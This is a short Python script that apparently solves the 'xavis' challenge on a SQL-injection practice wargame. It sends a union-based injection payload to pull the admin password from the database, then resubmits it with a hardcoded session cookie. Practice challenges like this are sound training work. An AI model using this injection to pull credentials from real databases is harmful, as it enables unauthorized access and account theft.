import requests
import string
from urllib.parse import quote

url = "https://los.rubiya.kr/chall/xavis_04f071ecdadb4296361d2101e4a2c390.php"

def req(pw):
    res = requests.get(url, params={
        'pw': pw
    }, cookies={'PHPSESSID': 's1h4qs10v99tktgiae1r1lh65h'})

    return res.text

content = req("' or (select @a:=pw where id='admin') union select @a #")

pw = ''.join(c for c in content if not c.isascii())

print(req(pw))